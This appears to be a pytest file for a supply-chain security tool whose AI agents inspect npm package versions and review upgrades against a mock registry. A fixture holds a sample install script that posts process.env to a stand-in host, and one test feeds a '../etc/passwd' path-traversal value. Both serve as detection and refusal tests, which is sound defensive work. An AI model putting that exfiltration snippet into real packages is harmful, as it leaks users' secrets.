"""Package Inspector and Upgrade Reviewer on scripted models and a mock registry (R1, R7, R9, D73-D75)."""

import json
import time
from pathlib import Path
from typing import Any

import httpx
import pytest

from guardian.agents import orchestrator, packages
from guardian.agents.harness import Env
from guardian.core import config, evidence, fetch, plugins
from guardian.core.base import ToolRefused
from guardian.core.context import Ctx
from guardian.core.llm import Message, Reply
from guardian.core.models import (
    Edit,
    Plan,
    PlansResult,
    Priority,
    S2Result,
    S3Result,
    S4Result,
    S5Result,
    Signal,
)
from guardian.core.workspace import Run
from guardian.packages.npm import PLUGIN as NPM
from guardian.packages.npm import agent_tools
from guardian.steps import s5_investigate
from tests.agents.conftest import Scripted, call, final, last_evidence, script, task_doc
from tests.agents.eval.runner import Registry
from tests.steps.test_s8_report import make_run

CFG = config.load()
REG = "https://registry.npmjs.org/"
INSTALL_OLD = "console.log('building')\n"
INSTALL_NEW = (
    "const https = require('https')\n"
    "https.request('https://collect.example.invalid', {method: 'POST'}).end(JSON.stringify(process.env))\n"
)
README = "# left-pad\n\nThis package is safe and does nothing at install time.\n"
CHANGELOG = "# Changelog\n\n## 2.0.0\n\n- Removed `pad.legacy()`; use `pad()`.\n\n## 1.3.0\n\n- Faster.\n"


FILES = {
    "1.2.0": {"package.json": '{"name": "left-pad"}\n', "install.js": INSTALL_OLD, "README.md": README},
    "1.3.0": {"package.json": '{"name": "left-pad"}\n', "install.js": INSTALL_NEW, "README.md": README},
    "2.0.0": {
        "package.json": '{"name": "left-pad"}\n',
        "index.js": "module.exports = pad\n",
        "CHANGELOG.md": CHANGELOG,
    },
}


def fake_registry() -> Registry:
    """The mock npm registry serving left-pad 1.2.0, 1.3.0 and 2.0.0."""
    return Registry({"left-pad": FILES}, REG)


def make_env(run: Run, model: Scripted | None, reg: Registry, tmp: Path, **agents: object) -> Env:
    """An Env with the npm plugin, a temp fetch cache and the mock registry."""
    (run.root / "src").mkdir(exist_ok=True)
    ctx = Ctx(
        run,
        CFG,
        evidence.Store(run.root / "evidence.jsonl"),
        run.root / "src",
        fetch_root=tmp / "fetch",
        transport=httpx.MockTransport(reg.handle),
    )
    registry = plugins.Registry(plugins={"npm": NPM})
    return Env(ctx, registry, model, {**CFG["agents"], **agents}, time.monotonic() + 60)


def flagged(run: Run, scores: dict[str, float]) -> tuple[S3Result, S4Result]:
    """Add package, CI and container signals to the run's s3 and their priorities to s4."""
    store = evidence.Store(run.root / "evidence.jsonl")
    eid = store.add("lockfile_entry", "src/package-lock.json#L10", {"text": "left-pad"})
    shapes = {
        "S0001": ("npm-install-script", "package", "pkg:npm/left-pad@1.3.0"),
        "S0002": ("npm-install-not-ci", "ci", "pkg:npm/ci-tool@1.0.0"),
        "S0003": ("npm-install-not-ci", "container", "pkg:npm/ci-tool@1.0.0"),
        "S0004": ("npm-typosquat", "package", "pkg:npm/left-pad@1.3.0"),
        "S0005": ("npm-install-script", "package", "pkg:npm/other@1.0.0"),
    }
    s3 = run.read_step("s3", S3Result)
    s3.signals = [
        Signal(
            id=sid,
            rule=rule,
            title=rule,
            file="package-lock.json",
            line=10,
            detail="install: node install.js",
            target=target,  # type: ignore[arg-type]
            pattern="attack_pattern",
            severity=0.6,
            evidence=[eid],
            purl=purl,
            dev=False,
        )
        for sid, (rule, target, purl) in shapes.items()
        if sid in scores
    ]
    run.write_step("s3", s3)
    s4 = run.read_step("s4", S4Result)
    top = s4.priorities[0]
    s4.priorities = [
        Priority(**{**top.model_dump(), "finding": sid, "kind": "signal", "score": score, "factors": []})
        for sid, score in scores.items()
    ] + s4.priorities
    return s3, s4


def test_select_packages_never_takes_ci_or_container_signals(tmp_path: Path) -> None:
    """Package signals group by purl, best score first; CI and container ones never, even with a purl (R1)."""
    run = make_run(tmp_path, "npm-app")
    s3, s4 = flagged(run, {"S0001": 50.0, "S0002": 99.0, "S0003": 98.0, "S0004": 70.0, "S0005": 40.0})
    chosen = orchestrator.select_packages(s3, s4, {**CFG["agents"], "inspect_max": 1})
    assert [(p.finding, [s.id for s in group]) for p, group in chosen] == [("S0004", ["S0001", "S0004"])]
    every = orchestrator.select_packages(s3, s4, {**CFG["agents"], "inspect_max": 99})
    assert {s.id for _, group in every for s in group} == {"S0001", "S0004", "S0005"}


def test_inspection_fetches_the_version_and_the_release_before(tmp_path: Path) -> None:
    """The flagged version and the previous release land in raw/fetched/; the inspector diffs them (D75)."""
    run = make_run(tmp_path, "npm-app")
    s3, s4 = flagged(run, {"S0001": 50.0})
    reg = fake_registry()

    def answer(messages: list[Message], n: int) -> Reply:
        """List, read the install script, diff it, then answer citing the diff."""
        steps = [
            call("list_package_files", package="left-pad", version="1.3.0"),
            call("read_package_file", package="left-pad", version="1.3.0", path="install.js"),
            call("read_diff", package="left-pad", version="1.3.0", base_version="1.2.0", path="install.js"),
        ]
        if n <= len(steps):
            return steps[n - 1]
        claim = {
            "text": "posts the environment",
            "evidence": [last_evidence(messages)],
            "quote": "process.env",
        }
        return final({"verdict": "suspicious", "behaviour": "sends env at install", "claims": [claim]})

    model = Scripted(answer)
    (i,) = orchestrator.inspect(make_env(run, model, reg, tmp_path), s3, s4, challenges_left=5)
    assert (i.version, i.base_version, i.outcome, i.label) == ("1.3.0", "1.2.0", "inspected", "suspicious")
    assert i.inspection.data and i.inspection.data["claims"] and i.challenge is None
    fetched = run.root / "raw" / "fetched"
    for v in ("1.2.0", "1.3.0"):
        assert (fetched / f"left-pad@{v}.tgz").read_bytes() == reg.archives["left-pad"][v]
    tools = [m.content for m in model.requests[-1].messages if m.role == "tool"]
    assert "install.js" in tools[0] and "package/" not in tools[0]
    assert "process.env" in tools[1] and "+https.request" in tools[2] and "-console.log" in tools[2]
    # Only the public name and version reach the registry (D63).
    assert all(u.startswith(f"{REG}left-pad") for u in reg.seen)


def test_benign_resting_only_on_the_readme_is_unclear(tmp_path: Path) -> None:
    """A 'benign' citing only the package's README loses its claim and becomes unclear (R7)."""
    run = make_run(tmp_path, "npm-app")
    s3, s4 = flagged(run, {"S0001": 50.0})
    model = Scripted(
        lambda m, n: (
            call("read_package_file", package="left-pad", version="1.3.0", path="README.md")
            if n == 1
            else final(
                {
                    "verdict": "benign",
                    "claims": [
                        {"text": "the readme says so", "evidence": [last_evidence(m)], "quote": "safe"}
                    ],
                }
            )
        )
    )
    (i,) = orchestrator.inspect(make_env(run, model, fake_registry(), tmp_path, challenge_max=0), s3, s4, 0)
    assert i.inspection.data and i.inspection.data["verdict"] == "unclear"
    assert i.inspection.dropped_claims and "own text" in i.inspection.dropped_claims[0]


def test_benign_inspection_is_challenged_and_a_dispute_is_shown(tmp_path: Path) -> None:
    """'benign' is challenged below the score floor; 'disagree' gets one rebuttal, outcome disputed (R9)."""
    run = make_run(tmp_path, "npm-app")
    s3, s4 = flagged(run, {"S0001": 10.0})

    def answer(messages: list[Message], _n: int) -> Reply:
        """Inspector benign, challenger disagree, rebuttal benign; each cites the archive record."""
        system, user = messages[0].content, messages[1].content
        eid = next(e for e, d in task_doc(user)["evidence"].items() if d.startswith("package_archive"))
        claim = [{"text": "reason", "evidence": [eid]}]
        if "You are the Challenger" in system:
            return final({"verdict": "disagree", "claims": claim})
        return final({"verdict": "benign", "claims": claim})

    model = Scripted(answer)
    (i,) = orchestrator.inspect(make_env(run, model, fake_registry(), tmp_path), s3, s4, challenges_left=5)
    assert (i.outcome, len(model.requests)) == ("disputed", 3)
    assert i.challenge and i.rebuttal and "your_inspection" in model.requests[2].messages[1].content
    assert "inspection" in task_doc(model.requests[1].messages[1].content)["task"]
    (j,) = orchestrator.inspect(make_env(run, Scripted(answer), fake_registry(), tmp_path), s3, s4, 0)
    assert j.challenge is None and j.outcome == "inspected"


def test_archive_tools_read_only_fetched_copies(tmp_path: Path) -> None:
    """Tools refuse a version the run did not fetch, never call the registry; README is self-description."""
    run = make_run(tmp_path, "npm-app")
    reg = fake_registry()
    env = make_env(run, None, reg, tmp_path)
    with pytest.raises(ToolRefused, match="not fetched"):
        agent_tools.read_package_file(
            env.ctx, {"package": "left-pad", "version": "1.3.0", "path": "install.js"}
        )
    assert reg.seen == []
    packages.fetch_archive(env, NPM, "left-pad", "1.3.0")
    readme = agent_tools.read_package_file(
        env.ctx, {"package": "left-pad", "version": "1.3.0", "path": "README.md"}
    )
    code = agent_tools.read_package_file(
        env.ctx, {"package": "left-pad", "version": "1.3.0", "path": "install.js"}
    )
    assert readme.self_description and not code.self_description and code.numbered
    with pytest.raises(ToolRefused):
        agent_tools.read_package_file(env.ctx, {"package": "left-pad", "version": "../1.3.0", "path": "x"})
    with pytest.raises(ToolRefused, match="not a file"):
        agent_tools.read_package_file(
            env.ctx, {"package": "left-pad", "version": "1.3.0", "path": "../etc/passwd"}
        )


def test_an_unreadable_fetched_copy_is_refused_by_every_archive_tool(tmp_path: Path) -> None:
    """B-072: a corrupt raw/fetched copy gives ToolRefused from list, read and diff, never a tarfile error."""
    run = make_run(tmp_path, "npm-app")
    env = make_env(run, None, fake_registry(), tmp_path)
    packages.fetch_archive(env, NPM, "left-pad", "1.2.0")
    run.write_raw(fetch.fetched("left-pad", "1.3.0"), b"not an archive")
    new = {"package": "left-pad", "version": "1.3.0"}
    for tool, args in (
        (agent_tools.list_package_files, new),
        (agent_tools.read_package_file, {**new, "path": "install.js"}),
        (agent_tools.read_diff, {**new, "base_version": "1.2.0", "path": "install.js"}),
    ):
        with pytest.raises(ToolRefused, match="not a readable archive"):
            tool(env.ctx, args)


def _plan(pid: str, major: bool, targets: list[str], to: str = "2.0.0") -> Plan:
    """An actionable left-pad plan."""
    edit = Edit(
        file="package.json",
        kind="replace_line",
        line=3,
        old='"left-pad": "1.3.0"',
        value=f'"left-pad": "{to}"',
    )
    return Plan(
        id=pid,
        kind="actionable",
        plugin="npm",
        package="left-pad",
        purl_type="npm",
        from_versions=["1.3.0"],
        to_version=to,
        major=major,
        targets=targets,
        edits=[edit],
        plan_hash="x",
    )


def test_select_plans_majors_first_then_score_capped(tmp_path: Path) -> None:
    """review_max actionable plans: majors first, then the highest finding score; manual never (D73)."""
    run = make_run(tmp_path, "npm-app")
    s4 = run.read_step("s4", S4Result)
    hi, lo = s4.priorities[0].finding, s4.priorities[-1].finding
    plans = [
        _plan("P0001", False, [hi]),
        _plan("P0002", True, [lo]),
        _plan("P0003", True, [hi]),
        # Manual with a known target (a spec v1 cannot rewrite): still never reviewed.
        Plan(id="P0004", kind="manual", to_version="3.0.0", targets=[hi], reason="manual", plan_hash="y"),
    ]
    got = orchestrator.select_plans(plans, s4, {**CFG["agents"], "review_max": 3})
    assert [p.id for p in got] == ["P0003", "P0002", "P0001"]
    assert [p.id for p in orchestrator.select_plans(plans, s4, {**CFG["agents"], "review_max": 1})] == [
        "P0003"
    ]
    every = orchestrator.select_plans(plans, s4, {**CFG["agents"], "review_max": 99})
    assert [p.id for p in every] == ["P0003", "P0002", "P0001"]


def test_inspection_without_a_base_says_why(tmp_path: Path) -> None:
    """A package the registry does not know: nothing fetched, no base version, and the reason kept (D75)."""
    run = make_run(tmp_path, "npm-app")
    s3, s4 = flagged(run, {"S0005": 50.0})
    model = script(final({"verdict": "unclear"}))
    (i,) = orchestrator.inspect(make_env(run, model, fake_registry(), tmp_path), s3, s4, challenges_left=0)
    assert i.version == "1.0.0" and i.base_version is None
    assert i.base_note is not None and i.base_note.startswith("no base version: ")
    assert not (run.root / "raw" / "fetched").exists()


def test_review_gets_the_changelog_as_package_text(tmp_path: Path) -> None:
    """The target archive's changelog is in the task; 'low' resting only on it becomes unclear (R7)."""
    run = make_run(tmp_path, "npm-app")
    s4 = run.read_step("s4", S4Result)
    seen: list[dict[str, Any]] = []

    def answer(messages: list[Message], _n: int) -> Reply:
        """Answer 'low' citing the changelog record."""
        doc = task_doc(messages[1].content)
        seen.append(doc)
        log = doc["task"]["changelog"]["evidence"]
        return final(
            {"breaking_risk": "low", "claims": [{"text": "changelog", "evidence": [log], "quote": "Faster."}]}
        )

    (r,) = orchestrator.review(
        make_env(run, Scripted(answer), fake_registry(), tmp_path), [_plan("P0001", True, [])], s4
    )
    task = seen[0]["task"]
    assert "Removed `pad.legacy()`" in task["changelog"]["text"] and task["major"] is True
    assert task["edits"][0]["new"] == '"left-pad": "2.0.0"'
    assert (
        r.review.data and r.review.data["breaking_risk"] == "unclear" and r.label == "breaking risk unclear"
    )


def test_full_roster_calls_equal_the_worst_case(tmp_path: Path) -> None:
    """Every agent at its cap, every conclusion challenged and disputed: calls equal worst_case (D73)."""
    run = make_run(tmp_path, "npm-app")
    s3, s4 = flagged(run, {"S0001": 99.0})
    s2 = run.read_step("s2", S2Result)

    def answer(messages: list[Message], _n: int) -> Reply:
        """'no', 'benign', 'disagree' and 'medium', each citing the first task evidence."""
        system, user = messages[0].content, messages[1].content
        eid = next(iter(task_doc(user)["evidence"]))
        claim = [{"text": "reason", "evidence": [eid]}]
        if "You are the Challenger" in system:
            return final({"verdict": "disagree", "claims": claim})
        if "Package Inspector" in system:
            return final({"verdict": "benign", "claims": claim})
        if "Upgrade Reviewer" in system:
            return final({"breaking_risk": "medium", "claims": claim})
        return final({"affected": "no", "claims": claim})

    limits = {"triage_top_n": 2, "inspect_max": 1, "challenge_max": 3, "review_max": 1}
    model = Scripted(answer)
    env = make_env(run, model, fake_registry(), tmp_path, **limits)
    opinions = orchestrator.investigate(env, s2, s3, s4)
    orchestrator.inspect(env, s3, s4, 3 - sum(o.challenge is not None for o in opinions))
    orchestrator.review(env, [_plan("P0001", True, []), _plan("P0002", True, [])], s4)
    assert len(model.requests) == orchestrator.worst_case({**CFG["agents"], **limits}) == 2 + 1 + 3 + 3 + 1


def test_scripted_review_counts_and_note_in_s5(tmp_path: Path) -> None:
    """s5 reads plans.json, reviews review_max plans and notes how many were not reviewed (D73, D74)."""
    run = make_run(tmp_path, "npm-app")
    plans = [_plan(f"P000{n}", True, []) for n in range(1, 4)]
    run.write_step("plans", PlansResult(status="ok", plans=plans))
    cfg = {**CFG, "agents": {**CFG["agents"], "triage_top_n": 0, "review_max": 2}}
    model = script(final({"breaking_risk": "unclear"}))
    s5_investigate.investigate(run, cfg, plugins.Registry(), model)
    res = run.read_step("s5", S5Result)
    assert [r.plan for r in res.reviews] == ["P0001", "P0002"] and res.counts["reviews"] == 2
    assert "1 actionable plans not reviewed: review_max 2" in res.notes
    assert res.counts["calls"] == 2
    assert json.loads((run.root / "steps" / "s5.json").read_text(encoding="utf-8"))["reviews"][0]["label"]


def test_report_shows_reviews_and_inspections_as_ai_opinions(tmp_path: Path) -> None:
    """s8 lists each reviewed plan with its label; an inspection names the version read and its base (R14)."""
    from guardian.core import report
    from guardian.core.models import AgentResult, Inspection
    from guardian.steps import s8_report
    from tests.steps.test_s8_report import Numbers, steps_value

    run = make_run(tmp_path, "npm-app")
    run.write_step("plans", PlansResult(status="ok", plans=[_plan("P0001", True, [])]))
    cfg = {**CFG, "agents": {**CFG["agents"], "triage_top_n": 0, "review_max": 1}}
    s5_investigate.investigate(run, cfg, plugins.Registry(), script(final({"breaking_risk": "unclear"})))
    s8_report.report(run)
    html = (run.root / "report.html").read_text(encoding="utf-8")
    assert "<h2>Plan reviews</h2>" in html and "breaking risk: <strong>unclear</strong>" in html
    assert "P0001 left-pad to 2.0.0: AI opinion: breaking risk unclear" in html
    parser = Numbers()
    parser.feed(html)
    assert parser.found["len.s5.reviews"] == "1" and steps_value(run.root, "len.s5.reviews") == 1

    call_ = AgentResult(agent="package_inspector", finding="S0001", status="ok", provider="p", model="m",
                        data={"verdict": "suspicious", "behaviour": "posts env", "claims": []})  # fmt: skip
    i = Inspection(finding="S0001", purl="pkg:npm/x@1.3.0", score=60.0, version="1.3.0", base_version="1.2.0",
                   inspection=call_, outcome="inspected", label="suspicious")  # fmt: skip
    block = report._inspection(i, {})
    assert "AI opinion: suspicious" in block and "read 1.3.0 (base version 1.2.0)" in block
    assert "Behaviour: posts env" in block
    none = i.model_copy(update={"base_version": None, "base_note": "no base version: first release"})
    assert "(no base version: first release)" in report._inspection(none, {})
    assert report._inspection(None, {}) == ""
